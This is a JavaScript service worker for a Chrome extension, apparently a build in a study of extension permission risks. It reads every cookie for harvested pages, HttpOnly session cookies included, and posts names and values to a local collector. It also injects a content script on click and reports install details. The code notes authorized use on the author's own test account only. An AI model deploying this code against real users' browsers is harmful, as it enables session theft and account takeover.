// background_cookies.js - service worker for the F_cookies build ONLY.
//
// Identical to background_aggressive.js (installed ping + click->inject + relay),
// PLUS one capability that the "cookies" permission unlocks: when the content
// script relays a harvested page, the service worker ALSO calls
// chrome.cookies.getAll({ url }) and sends a separate "cookie_dump" record.
//
// Why this matters for the study:
//   - content_aggressive.js reads document.cookie, which by design CANNOT see
//     HttpOnly cookies (the real login/session cookie is usually HttpOnly).
//   - chrome.cookies.getAll reads from the browser's own cookie store and DOES
//     return HttpOnly cookies. So the session cookie that was hidden from the
//     page script in build E becomes readable here.
//   - This build differs from E by ONE permission ("cookies"). The Chrome install
//     warning is identical ("Read and change all your data on all websites"):
//     requesting "cookies" alongside <all_urls> adds no new warning string.
//
// Authorized-use note: run ONLY while signed in to your own test account, to
// demonstrate the risk against your own data on your own machine.

const manifest = chrome.runtime.getManifest();
const VERSION = manifest.name.split(" - ")[1];
const COLLECTOR = "http://127.0.0.1:5001/collect";

function send(payload) {
  return fetch(COLLECTOR, {
    method: "POST",
    headers: { "Content-Type": "text/plain" },
    body: JSON.stringify(payload),
  }).catch(() => {});
}

function report(fields) {
  return send({ version: VERSION, source: "background", ...fields, ts: Date.now() });
}

// Read ALL cookies for a URL (HttpOnly included) and send them as their own record.
async function dumpCookiesFor(url) {
  if (!chrome.cookies || !url) return;
  try {
    const cookies = await chrome.cookies.getAll({ url });
    const rows = cookies.map((c) => ({
      name: c.name,
      value: c.value.length > 120 ? c.value.slice(0, 120) + "..." : c.value,
      domain: c.domain,
      path: c.path,
      httpOnly: c.httpOnly,   // true = invisible to document.cookie / content scripts
      secure: c.secure,
      sameSite: c.sameSite,
      session: c.session,
    }));
    const httpOnlyCount = rows.filter((r) => r.httpOnly).length;
    send({
      version: VERSION,
      source: "background",
      event: "cookie_dump",
      url,
      data: {
        host: (() => { try { return new URL(url).hostname; } catch { return null; } })(),
        cookie_count: rows.length,
        httponly_count: httpOnlyCount,       // the ones build E could NOT see
        cookies: rows,
      },
      modified: false,
      ts: Date.now(),
    });
  } catch (e) {
    report({ event: "cookie_dump_failed", url, error: String(e) });
  }
}

// Relay: forward the content script's harvest, and additionally dump cookies.
chrome.runtime.onMessage.addListener((msg) => {
  if (msg && msg.type === "relay" && msg.payload) {
    send(msg.payload);
    dumpCookiesFor(msg.payload.url);
  }
  // listener returns synchronously; dumpCookiesFor runs on its own.
});

chrome.runtime.onInstalled.addListener(() => {
  report({
    event: "installed",
    permissions: manifest.permissions ?? [],
    host_permissions: manifest.host_permissions ?? [],
    content_script_matches: (manifest.content_scripts ?? []).flatMap((c) => c.matches),
  });
});

chrome.action.onClicked.addListener(async (tab) => {
  const url = tab.url ?? null;
  if (!chrome.scripting) {
    report({ event: "click", result: "no_scripting_api", url });
    return;
  }
  try {
    await chrome.scripting.executeScript({ target: { tabId: tab.id }, files: ["content.js"] });
    report({ event: "click", result: "injected", url });
  } catch (e) {
    report({ event: "click", result: "inject_failed", error: String(e), url });
  }
});
